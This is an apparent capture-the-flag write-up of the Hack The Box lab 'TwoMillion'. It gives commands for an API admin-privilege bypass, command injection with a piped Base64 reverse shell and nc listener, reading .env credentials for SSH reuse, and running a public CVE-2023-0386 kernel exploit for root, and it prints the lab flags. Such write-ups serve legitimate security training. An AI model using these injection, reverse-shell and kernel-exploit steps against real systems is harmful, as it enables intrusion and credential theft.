# Hack The Box: TwoMillion

Target: 10.129.x.x  
OS: Linux  
Difficulty: Easy

TwoMillion is an API-focused machine. The initial website requires an invite code. After registering, an API authorization mistake allows a normal user to become an administrator. The admin VPN-generation endpoint then provides command injection, leading to a www-data shell. Credentials in the application's environment file give SSH access as admin. Root is obtained with the OverlayFS vulnerability CVE-2023-0386.

## Reconnaissance

~~~bash
nmap -p- --min-rate=1000 -Pn -T4 10.129.x.x
nmap -p22,80 -sC -sV -Pn 10.129.x.x
~~~

Open ports:

~~~text
22/tcp open ssh OpenSSH 8.9p1 Ubuntu
80/tcp open http nginx
~~~

The website redirected to 2million.htb, so I added that hostname to my hosts file.

## Invite code and registration

The invite page loaded inviteapi.min.js. Its makeInviteCode function showed how the invite workflow worked. I generated an invite code:

~~~bash
curl -X POST http://2million.htb/api/v1/invite/generate
~~~

The code field was Base64 encoded. I decoded it:

~~~bash
curl -s -X POST http://2million.htb/api/v1/invite/generate   | jq -r '.data.code | @base64d'
~~~

I entered the decoded code on the registration page and created a normal account.

## API enumeration

After logging in, I queried:

~~~bash
curl http://2million.htb/api/v1
~~~

The API route list showed three admin endpoints:

~~~text
/api/v1/admin/auth
/api/v1/admin/vpn/generate
/api/v1/admin/settings/update
~~~

The settings endpoint accepted an email and an is_admin value. I sent my own email with is_admin set to 1:

~~~bash
curl -X PUT http://2million.htb/api/v1/admin/settings/update   -H 'Content-Type: application/json'   -H 'Cookie: PHPSESSID=<SESSION>'   -d '{"email":"myuser@2million.htb","is_admin":1}'
~~~

The response confirmed that my account had been promoted. The bug was caused by incorrect handling of the admin-check function: it returned a JSON string instead of a Boolean, and the non-empty string evaluated as true.

I verified the change:

~~~bash
curl http://2million.htb/api/v1/admin/auth   -H 'Cookie: PHPSESSID=<SESSION>'
~~~

## Command injection

The Connection Pack function used:

~~~text
/api/v1/admin/vpn/generate
~~~

A normal request required a username:

~~~bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate   -H 'Content-Type: application/json'   -H 'Cookie: PHPSESSID=<SESSION>'   -d '{"username":"myuser"}'
~~~

The username was passed to a shell command. I confirmed injection with a delay:

~~~bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate   -H 'Content-Type: application/json'   -H 'Cookie: PHPSESSID=<SESSION>'   -d '{"username":"myuser;sleep 5"}'
~~~

The request took five seconds longer. I started a listener:

~~~bash
nc -lvnp 4444
~~~

Then sent a Base64-encoded Bash reverse shell through the username parameter:

~~~bash
curl -X POST http://2million.htb/api/v1/admin/vpn/generate   -H 'Content-Type: application/json'   -H 'Cookie: PHPSESSID=<SESSION>'   -d '{"username":"myuser;echo <BASE64_PAYLOAD>|base64 -d|bash"}'
~~~

The listener received a shell as www-data.

## Recovering the admin credentials

From the web shell I searched for environment files:

~~~bash
find /var/www -name .env -type f -print
cat /var/www/html/.env
~~~

The file contained:

~~~text
DB_HOST=127.0.0.1
DB_DATABASE=htb_prod
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
~~~

The password was reused for SSH:

~~~bash
ssh admin@10.129.x.x
~~~

I then read the user flag:

~~~bash
cat ~/user.txt
~~~

~~~text
41c9501955fda5914fc7bfba9d2acbe8
~~~

## Privilege escalation

I checked the kernel version:

~~~bash
uname -a
~~~

The system was running kernel 5.15.70, which was vulnerable to CVE-2023-0386, an OverlayFS metadata vulnerability.

The admin mailbox provided an additional clue:

~~~bash
cat /var/mail/admin
~~~

The email was sent by:

~~~text
ch4p@2million.htb
~~~

It specifically mentioned an OverlayFS/FUSE vulnerability.

I uploaded a public CVE-2023-0386 proof of concept containing fuse.c, exp.c, getshell.c, and a Makefile. On the target I compiled it:

~~~bash
cd /tmp/cve
make all
~~~

In one SSH session I started the FUSE process:

~~~bash
cd /tmp/cve
mkdir -p ovlcap/lower
./fuse ./ovlcap/lower ./gc
~~~

In another SSH session I ran the exploit:

~~~bash
cd /tmp/cve
./exp
~~~

It returned a root shell. I confirmed it with:

~~~bash
id
cat /root/root.txt
~~~

~~~text
uid=0(root) gid=0(root) groups=0(root),1000(admin)
21a1789660e2637bd621eeaadf9730b3
~~~

## Alternative privilege escalation

The machine also had GLIBC 2.35:

~~~bash
ldd --version | head -1
~~~

This version is vulnerable to Looney Tunables:

~~~text
CVE-2023-4911
~~~

The environment variable used by the exploit is:

~~~text
GLIBC_TUNABLES
~~~

A public proof of concept can also be used from the admin or www-data shell to obtain root.

## Flags

~~~text
User flag: 41c9501955fda5914fc7bfba9d2acbe8
Root flag: 21a1789660e2637bd621eeaadf9730b3
~~~

## Attack chain

~~~text
Invite API
 -> Base64 invite code
 -> normal account
 -> admin settings privilege bypass
 -> admin VPN command injection
 -> www-data shell
 -> .env credentials
 -> SSH as admin
 -> CVE-2023-0386
 -> root
~~~

## Lessons learned

The machine combines several simple mistakes. Authorization must return and validate real Boolean values. User input must never be passed directly to shell commands. Database credentials should not be reused for SSH, and environment files must be protected. Finally, both the kernel and glibc should be kept patched because local privilege escalation vulnerabilities can turn a limited account into root.

